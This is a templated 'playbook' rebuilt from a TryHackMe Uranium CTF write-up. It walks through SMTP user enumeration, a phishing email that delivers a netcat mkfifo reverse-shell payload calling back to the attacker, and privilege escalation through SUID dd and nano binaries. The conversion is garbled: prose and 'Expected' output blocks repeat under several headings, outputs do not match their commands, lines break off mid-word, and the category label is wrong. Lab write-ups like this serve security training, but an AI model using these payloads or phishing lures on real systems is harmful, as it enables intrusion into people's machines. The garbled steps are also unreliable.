# Uranium CTF

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-64AD6E9E4AE17B16`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Uranium-CTF/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Uranium-CTF/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe Uranium CTF room, you'll learn: Phishing, social engineering and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Concept

Welcome to my another writeup! In this TryHackMe Uranium CTF room, you'll learn: Phishing, social engineering and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Objective

Reproduce the documented solution for Uranium CTF and recover the flag.

## Prerequisites

- Install: apt install binutils

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- SMTP on Port 25
- HTTP on Port 80
- Initial Foothold

## Tools

gobuster, ffuf, curl, wget, netcat, socat, python, strings, file, wireshark, ghidra, git

## Phases

### enumeration: Service Enumeration

In this room's description, it gave us one of their employees' twitter account. Let's enumerate his account! In here, we see there is a domain for this room's company! Found domain: uranium.thm So, we can send an application file (filename: "application") to user hakanbey mail account. *Then, he'll open and review all applications one by one!* Armed with above information, we can try to phish user hakanbey, which will then gain initial foothold? As usual, scan the machine for open ports via rust

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Uranium-CTF)-[2023.02.10|09:24:40(HKT)]
└> echo "$RHOSTS uranium.thm" | sudo tee -a /etc/hosts
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Uranium-CTF)-[2023.02.10|09:23:46(HKT)]
└> export RHOSTS={target_ip}  
┌[siunam♥earth]-(~/ctf/thm/ctf/Uranium-CTF)-[2023.02.10|09:23:57(HKT)]
└> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT   STATE SERVICE REASON  VERSION
22/tcp open  ssh     syn-ack OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 a13cd7e9d0854033d507163208633105 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDMwJfFdIx+ajk4m+SaA9FCONx/arQgXZx22oViZpzp6QSuMYI3u4GXubPf+P/1AKjrdTZ2UtLt3HszSNuf3V/RMQgvXYrPGFmClvfnZZ88an/oz38l4aGTnZ1LJ8upLU90METx4YXcA9uM3u0dECXfUMqFHX+wwFxP/WKUJ7lX3Ae7H+Uj2Bwrw76d8Ndwf3a/EDZ6gTzYTgrgprZQeBbriJM9yrjljakLNCajdDzjtDSQs+wXwme2MXx8u7aAZ4ofL7cuGxCPil2R92HWrKomMQ7Iyd9SMre3rCLhSOhbYnJGTwl3P6fEqCPqp2shMO2AYVrgz0jC6ou8iM3jGe4t
|   256 24810c3a9155a0659e36587151136c34 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBBZPRLpPW1xp0xWpgkGv

### analysis: SMTP on Port 25

In here, we can use nc to connect to the mail server, and enumerate users: We can confirm there is a user called hakanbey. Also, we can send an evil application to him according to hakanbey's twitter account. However, before we do that, let's keep enumerate.

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Uranium-CTF)-[2023.02.10|09:30:55(HKT)]
└> nc -nv $RHOSTS 25
(UNKNOWN) [{target_ip}] 25 (smtp) open
220 uranium ESMTP Postfix (Ubuntu)
VRFY hakanbey
252 2.0.0 hakanbey
VRFY test
550 5.1.1 : Recipient address rejected: User unknown in local recipient table
```

### analysis: HTTP on Port 80

Home page: This page seems empty, let's enumerate hidden directories and files via gobuster: Nothing stands out. Then fuzz subdomains via ffuf: Again, nothing...

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Uranium-CTF)-[2023.02.10|09:38:19(HKT)]
└> gobuster dir -u http://uranium.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 100
[...]
/images               (Status: 301) [Size: 311] [--> http://uranium.thm/images/]
/assets               (Status: 301) [Size: 311] [--> http://uranium.thm/assets/]
/server-status        (Status: 403) [Size: 276]
┌[siunam♥earth]-(~/ctf/thm/ctf/Uranium-CTF)-[2023.02.10|09:41:08(HKT)]
└> gobuster dir -u http://uranium.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-files.txt -t 100 
[...]
/index.html           (Status: 200) [Size: 10351]
/LICENSE.txt          (Status: 200) [Size: 17128]
/.htaccess            (Status: 403) [Size: 276]
/.                    (Status: 200) [Size: 10351]
/.html                (Status: 403) [Size: 276]
/README.txt           (Status: 200) [Size: 771]
/.htpasswd            (Status: 403) [Size: 276]
/.htm                 (Status: 403) [Size: 276]
/.htpasswds    
...
┌[siunam♥earth]-(~/ctf/thm/ctf/Uranium-CTF)-[2023.02.10|09:47:57(HKT)]
└> ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -u http://uranium.thm/ -H "Host: FUZZ.uranium

### exploitation: Initial Foothold

Hmm... Let's go back to SMTP. In SMTP, we can send a mail. Let's try to send an application mail with a Bash reverse shell! According to HackTricks, we can send via sendEmail Linux command: Armed with above information, let's first create an "application" file, which is a Netcat reverse shell: Next, setup a nc listener: Then, send the mail: Fun fact: The body message is generated via AI: After that, wait for a while and you should get a reverse shell: I'm user hakanbey! Stable shell via socat: u

```bash
root@kali:~# sendEmail -t itdept@victim.com -f techsupport@bestcomputers.com -s {target_ip} -u Important Upgrade Instructions -a /tmp/BestComputers-UpgradeInstructions.pdf
Reading message body from STDIN because the '-m' option was not used.
If you are manually typing in a message:
  - First line must be received within 60 seconds.
  - End manual input with a CTRL-D on its own line.

IT Dept,

We are sending this important file to all our customers. It contains very important instructions for upgrading and securing your software. Please read and let us know if you have any problems.

Sincerely,
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Uranium-CTF)-[2023.02.10|16:22:00(HKT)]
└> sudo nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 39422
bash: cannot set terminal process group (1707): Inappropriate ioctl for device
bash: no job control in this shell
hakanbey@uranium:~$ whoami;hostname;id;ip a
whoami;hostname;id;ip a
hakanbey
uranium
uid=1000(hakanbey) gid=1000(hakanbey) groups=1000(hakanbey)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:be:8f:48:ed:61 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 2189sec pref

### exploitation: Initial Foothold (command 2)

Hmm... Let's go back to SMTP. In SMTP, we can send a mail. Let's try to send an application mail with a Bash reverse shell! According to HackTricks, we can send via sendEmail Linux command: Armed with above information, let's first create an "application" file, which is a Netcat reverse shell: Next, setup a nc listener: Then, send the mail: Fun fact: The body message is generated via AI: After that, wait for a while and you should get a reverse shell: I'm user hakanbey! Stable shell via socat: u

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Uranium-CTF)-[2023.02.10|16:13:17(HKT)]
└> echo 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc {target_ip} 443 >/tmp/f' > application
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Uranium-CTF)-[2023.02.10|16:22:00(HKT)]
└> sudo nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 39422
bash: cannot set terminal process group (1707): Inappropriate ioctl for device
bash: no job control in this shell
hakanbey@uranium:~$ whoami;hostname;id;ip a
whoami;hostname;id;ip a
hakanbey
uranium
uid=1000(hakanbey) gid=1000(hakanbey) groups=1000(hakanbey)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:be:8f:48:ed:61 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 2189sec pref

### exploitation: Initial Foothold (command 3)

Hmm... Let's go back to SMTP. In SMTP, we can send a mail. Let's try to send an application mail with a Bash reverse shell! According to HackTricks, we can send via sendEmail Linux command: Armed with above information, let's first create an "application" file, which is a Netcat reverse shell: Next, setup a nc listener: Then, send the mail: Fun fact: The body message is generated via AI: After that, wait for a while and you should get a reverse shell: I'm user hakanbey! Stable shell via socat: u

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Uranium-CTF)-[2023.02.10|16:22:00(HKT)]
└> sudo nc -lnvp 443
listening on [any] 443 ...
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Uranium-CTF)-[2023.02.10|16:22:00(HKT)]
└> sudo nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 39422
bash: cannot set terminal process group (1707): Inappropriate ioctl for device
bash: no job control in this shell
hakanbey@uranium:~$ whoami;hostname;id;ip a
whoami;hostname;id;ip a
hakanbey
uranium
uid=1000(hakanbey) gid=1000(hakanbey) groups=1000(hakanbey)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:be:8f:48:ed:61 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 2189sec pref

### analysis: hakanbey to kral4

Let's do some basic enumerations! System users: Found 3 system user: hakanbey, kral4, web SUID binaries: The /bin/dd looks sussy! However, it's only executable via user web and group kral4... User hakanbey can't execute it. Listening ports: Found internal port: 1234 Try to reach it: Hmm... "NOT AUTHORIZED"? hakanbey home directory: What's chat_with_kral4? It's an ELF 64-bit executable, and it's not stripped. Let's use strings to list all the strings inside it: Nope. Let's transfer the binary the

```bash
hakanbey@uranium:~$ ls -lah /bin/dd
-rwsr-x--- 1 web kral4 75K Apr 23  2021 /bin/dd
```

**Expected:** hakanbey@uranium:~$ cat /etc/passwd | grep '/bin/bash'
root:x:0:0:root:/root:/bin/bash
hakanbey:x:1000:1000:hakanbey:/home/hakanbey:/bin/bash
kral4:x:1001:1001:,,,:/home/kral4:/bin/bash
web:x:1002:1002:,,,:/home/web:/bin/bash
...
hakanbey@uranium:~$ find / -perm -4000 2>/dev/null
[...]
/bin/dd
...
hakanbey@uranium:~$ ls -lah
total 100K
drwxr-xr-x 7 hakanbey hakanbey 4.0K May  4  2021 .
drwxr-xr-x 4 root     root     4.0K Apr 23  2021 ..
lrwxrwxrwx 1 root     root        9 Apr 25  2021 .bash_history -> /dev/null
-rw-r--r-- 1 hakanbey hakanbey  220 Apr  4  2018 .bash_logout
-rw-r--r-- 1 hakanbey hakanbey 3.7K Apr  4  2018 .bashrc
drwx------ 2 hakanbey hakanbey 4.0K Apr  9  2021 .cache
-rwxrwxr-x 1 hakanbey hakanbey  49K Apr  9  2021 chat_with_kral4
drwxr-x--- 3 hakanbey hakanbey 4.0K Apr 10  2021 .config
drwx------ 4 hakanbey hakanbey 4.0K Apr 10  2021 .gnupg
drwxrwxr-x 3 hakanbey hakanbey 4.0K Apr  9  2021 .local
drwxrwxr-x 2 hakanbey hakanbey 4.0K Feb 10 08:43 mail_file
-rw-r--r-- 1 hakanbey hakanbey  807 Apr  4  2018 .profile
-rw-rw-r-- 1 hakanbey hakanbey   66 Apr  9  2021 .selected_editor
-rw-r--r-- 1 hakanbey hakanbey    0 Apr  9  2021 .sudo_as_admin_successful
-rw-rw-r-- 1 hak

### analysis: hakanbey to kral4 (command 2)

Let's do some basic enumerations! System users: Found 3 system user: hakanbey, kral4, web SUID binaries: The /bin/dd looks sussy! However, it's only executable via user web and group kral4... User hakanbey can't execute it. Listening ports: Found internal port: 1234 Try to reach it: Hmm... "NOT AUTHORIZED"? hakanbey home directory: What's chat_with_kral4? It's an ELF 64-bit executable, and it's not stripped. Let's use strings to list all the strings inside it: Nope. Let's transfer the binary the

```bash
hakanbey@uranium:~$ netstat -tunlp
(Not all processes could be identified, non-owned process info
 will not be shown, you would have to be root to see it all.)
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 127.0.0.1:1234          0.0.0.0:*               LISTEN      -
tcp        0      0 {target_ip}:53           0.0.0.0:*               LISTEN      -
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -
tcp        0      0 0.0.0.0:25              0.0.0.0:*               LISTEN      -
tcp6       0      0 :::80                   :::*                    LISTEN      -
tcp6       0      0 :::22                   :::*                    LISTEN      -
tcp6       0      0 :::25                   :::*                    LISTEN      -
udp        0      0 {target_ip}:68          0.0.0.0:*                           -
udp        0      0 {target_ip}:53           0.0.0.0:*                           -
```

**Expected:** hakanbey@uranium:~$ cat /etc/passwd | grep '/bin/bash'
root:x:0:0:root:/root:/bin/bash
hakanbey:x:1000:1000:hakanbey:/home/hakanbey:/bin/bash
kral4:x:1001:1001:,,,:/home/kral4:/bin/bash
web:x:1002:1002:,,,:/home/web:/bin/bash
...
hakanbey@uranium:~$ find / -perm -4000 2>/dev/null
[...]
/bin/dd
...
hakanbey@uranium:~$ ls -lah
total 100K
drwxr-xr-x 7 hakanbey hakanbey 4.0K May  4  2021 .
drwxr-xr-x 4 root     root     4.0K Apr 23  2021 ..
lrwxrwxrwx 1 root     root        9 Apr 25  2021 .bash_history -> /dev/null
-rw-r--r-- 1 hakanbey hakanbey  220 Apr  4  2018 .bash_logout
-rw-r--r-- 1 hakanbey hakanbey 3.7K Apr  4  2018 .bashrc
drwx------ 2 hakanbey hakanbey 4.0K Apr  9  2021 .cache
-rwxrwxr-x 1 hakanbey hakanbey  49K Apr  9  2021 chat_with_kral4
drwxr-x--- 3 hakanbey hakanbey 4.0K Apr 10  2021 .config
drwx------ 4 hakanbey hakanbey 4.0K Apr 10  2021 .gnupg
drwxrwxr-x 3 hakanbey hakanbey 4.0K Apr  9  2021 .local
drwxrwxr-x 2 hakanbey hakanbey 4.0K Feb 10 08:43 mail_file
-rw-r--r-- 1 hakanbey hakanbey  807 Apr  4  2018 .profile
-rw-rw-r-- 1 hakanbey hakanbey   66 Apr  9  2021 .selected_editor
-rw-r--r-- 1 hakanbey hakanbey    0 Apr  9  2021 .sudo_as_admin_successful
-rw-rw-r-- 1 hak

### analysis: hakanbey to kral4 (command 3)

Let's do some basic enumerations! System users: Found 3 system user: hakanbey, kral4, web SUID binaries: The /bin/dd looks sussy! However, it's only executable via user web and group kral4... User hakanbey can't execute it. Listening ports: Found internal port: 1234 Try to reach it: Hmm... "NOT AUTHORIZED"? hakanbey home directory: What's chat_with_kral4? It's an ELF 64-bit executable, and it's not stripped. Let's use strings to list all the strings inside it: Nope. Let's transfer the binary the

```bash
hakanbey@uranium:~$ curl -s http://127.0.0.1:1234/
NOT AUTHORIZED
```

**Expected:** hakanbey@uranium:~$ cat /etc/passwd | grep '/bin/bash'
root:x:0:0:root:/root:/bin/bash
hakanbey:x:1000:1000:hakanbey:/home/hakanbey:/bin/bash
kral4:x:1001:1001:,,,:/home/kral4:/bin/bash
web:x:1002:1002:,,,:/home/web:/bin/bash
...
hakanbey@uranium:~$ find / -perm -4000 2>/dev/null
[...]
/bin/dd
...
hakanbey@uranium:~$ ls -lah
total 100K
drwxr-xr-x 7 hakanbey hakanbey 4.0K May  4  2021 .
drwxr-xr-x 4 root     root     4.0K Apr 23  2021 ..
lrwxrwxrwx 1 root     root        9 Apr 25  2021 .bash_history -> /dev/null
-rw-r--r-- 1 hakanbey hakanbey  220 Apr  4  2018 .bash_logout
-rw-r--r-- 1 hakanbey hakanbey 3.7K Apr  4  2018 .bashrc
drwx------ 2 hakanbey hakanbey 4.0K Apr  9  2021 .cache
-rwxrwxr-x 1 hakanbey hakanbey  49K Apr  9  2021 chat_with_kral4
drwxr-x--- 3 hakanbey hakanbey 4.0K Apr 10  2021 .config
drwx------ 4 hakanbey hakanbey 4.0K Apr 10  2021 .gnupg
drwxrwxr-x 3 hakanbey hakanbey 4.0K Apr  9  2021 .local
drwxrwxr-x 2 hakanbey hakanbey 4.0K Feb 10 08:43 mail_file
-rw-r--r-- 1 hakanbey hakanbey  807 Apr  4  2018 .profile
-rw-rw-r-- 1 hakanbey hakanbey   66 Apr  9  2021 .selected_editor
-rw-r--r-- 1 hakanbey hakanbey    0 Apr  9  2021 .sudo_as_admin_successful
-rw-rw-r-- 1 hak

### analysis: kral4 to root

According to the enumeration result in user hakanbey session, we found /bin/dd binary has a SUID sticky bit, and it's owned by user web: That being said, we could escalate our privilege to user web! According to GTFOBins, we can write and read any file as user web: web_flag.txt: However, there's nothing we can do to escalate privilege to user web beside reading the flag... In /var/mail, we can see there are 2 mail files: Let's read kral4's mail! So, there's a SUID nano binary in kral4 home direc

```bash
kral4@uranium:~$ ls -lah /bin/dd
-rwsr-x--- 1 web kral4 75K Apr 23  2021 /bin/dd
```

**Expected:** kral4@uranium:~$ /bin/dd if=/var/www/html/web_flag.txt
<REDACTED_FLAG>
[...]
...
kral4@uranium:~$ ls -lah /var/mail/
total 16K
drwxrwsr-x  2 root     mail 4.0K Feb 17 08:26 .
drwxr-xr-x 14 root     root 4.0K Apr  9  2021 ..
-rw-------  1 hakanbey mail  938 Feb 17 08:26 hakanbey
-rw-------  1 kral4    mail 1.1K Apr 24  2021 kral4
...
kral4@uranium:~$ cat /var/mail/kral4 
[...]
From: "root@uranium.thm" 
To: "kral4@uranium.thm" 
[...]
I give SUID to the nano file in your home folder to fix the attack on our  index.html. Keep the nano there, in case it happens again.
[...]
...
kral4@uranium:~$ cd /home/kral4/
kral4@uranium:/home/kral4$ ls -lah
total 140K
drwxr-x--- 3 kral4 kral4 4.0K May  4  2021 .
drwxr-xr-x 4 root  root  4.0K Apr 23  2021 ..
lrwxrwxrwx 1 root  root     9 Apr 25  2021 .bash_history -> /dev/null
-rw-r--r-- 1 kral4 kral4  220 Apr  9  2021 .bash_logout
-rw-r--r-- 1 kral4 kral4 3.7K Apr  9  2021 .bashrc
-rwxr-xr-x 1 kral4 kral4 108K Apr  9  2021 chat_with_hakanbey
-rw-r--r-- 1 kral4 kral4    5 Feb 17 08:08 .check
drwxrwxr-x 3 kral4 kral4 4.0K Apr 10  2021 .local
-rw-r--r-- 1 kral4 kral4  807 Apr  9  2021 .profile
-rw-rw-r-- 1 kral4 kral4

### analysis: kral4 to root (command 2)

According to the enumeration result in user hakanbey session, we found /bin/dd binary has a SUID sticky bit, and it's owned by user web: That being said, we could escalate our privilege to user web! According to GTFOBins, we can write and read any file as user web: web_flag.txt: However, there's nothing we can do to escalate privilege to user web beside reading the flag... In /var/mail, we can see there are 2 mail files: Let's read kral4's mail! So, there's a SUID nano binary in kral4 home direc

```bash
kral4@uranium:/home/kral4$ cp /bin/nano .
kral4@uranium:/home/kral4$ ls -lah nano
-rwxr-xr-x 1 kral4 kral4 241K Feb 17 08:31 nano
```

**Expected:** kral4@uranium:~$ /bin/dd if=/var/www/html/web_flag.txt
<REDACTED_FLAG>
[...]
...
kral4@uranium:~$ ls -lah /var/mail/
total 16K
drwxrwsr-x  2 root     mail 4.0K Feb 17 08:26 .
drwxr-xr-x 14 root     root 4.0K Apr  9  2021 ..
-rw-------  1 hakanbey mail  938 Feb 17 08:26 hakanbey
-rw-------  1 kral4    mail 1.1K Apr 24  2021 kral4
...
kral4@uranium:~$ cat /var/mail/kral4 
[...]
From: "root@uranium.thm" 
To: "kral4@uranium.thm" 
[...]
I give SUID to the nano file in your home folder to fix the attack on our  index.html. Keep the nano there, in case it happens again.
[...]
...
kral4@uranium:~$ cd /home/kral4/
kral4@uranium:/home/kral4$ ls -lah
total 140K
drwxr-x--- 3 kral4 kral4 4.0K May  4  2021 .
drwxr-xr-x 4 root  root  4.0K Apr 23  2021 ..
lrwxrwxrwx 1 root  root     9 Apr 25  2021 .bash_history -> /dev/null
-rw-r--r-- 1 kral4 kral4  220 Apr  9  2021 .bash_logout
-rw-r--r-- 1 kral4 kral4 3.7K Apr  9  2021 .bashrc
-rwxr-xr-x 1 kral4 kral4 108K Apr  9  2021 chat_with_hakanbey
-rw-r--r-- 1 kral4 kral4    5 Feb 17 08:08 .check
drwxrwxr-x 3 kral4 kral4 4.0K Apr 10  2021 .local
-rw-r--r-- 1 kral4 kral4  807 Apr  9  2021 .profile
-rw-rw-r-- 1 kral4 kral4

### analysis: kral4 to root (command 3)

According to the enumeration result in user hakanbey session, we found /bin/dd binary has a SUID sticky bit, and it's owned by user web: That being said, we could escalate our privilege to user web! According to GTFOBins, we can write and read any file as user web: web_flag.txt: However, there's nothing we can do to escalate privilege to user web beside reading the flag... In /var/mail, we can see there are 2 mail files: Let's read kral4's mail! So, there's a SUID nano binary in kral4 home direc

```bash
kral4@uranium:/home/kral4$ ls -lah nano
-rwsrwxrwx 1 root root 241K Feb 17 08:31 nano
```

**Expected:** kral4@uranium:~$ /bin/dd if=/var/www/html/web_flag.txt
<REDACTED_FLAG>
[...]
...
kral4@uranium:~$ ls -lah /var/mail/
total 16K
drwxrwsr-x  2 root     mail 4.0K Feb 17 08:26 .
drwxr-xr-x 14 root     root 4.0K Apr  9  2021 ..
-rw-------  1 hakanbey mail  938 Feb 17 08:26 hakanbey
-rw-------  1 kral4    mail 1.1K Apr 24  2021 kral4
...
kral4@uranium:~$ cat /var/mail/kral4 
[...]
From: "root@uranium.thm" 
To: "kral4@uranium.thm" 
[...]
I give SUID to the nano file in your home folder to fix the attack on our  index.html. Keep the nano there, in case it happens again.
[...]
...
kral4@uranium:~$ cd /home/kral4/
kral4@uranium:/home/kral4$ ls -lah
total 140K
drwxr-x--- 3 kral4 kral4 4.0K May  4  2021 .
drwxr-xr-x 4 root  root  4.0K Apr 23  2021 ..
lrwxrwxrwx 1 root  root     9 Apr 25  2021 .bash_history -> /dev/null
-rw-r--r-- 1 kral4 kral4  220 Apr  9  2021 .bash_logout
-rw-r--r-- 1 kral4 kral4 3.7K Apr  9  2021 .bashrc
-rwxr-xr-x 1 kral4 kral4 108K Apr  9  2021 chat_with_hakanbey
-rw-r--r-- 1 kral4 kral4    5 Feb 17 08:08 .check
drwxrwxr-x 3 kral4 kral4 4.0K Apr 10  2021 .local
-rw-r--r-- 1 kral4 kral4  807 Apr  9  2021 .profile
-rw-rw-r-- 1 kral4 kral4

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Uranium-CTF/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Uranium-CTF/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
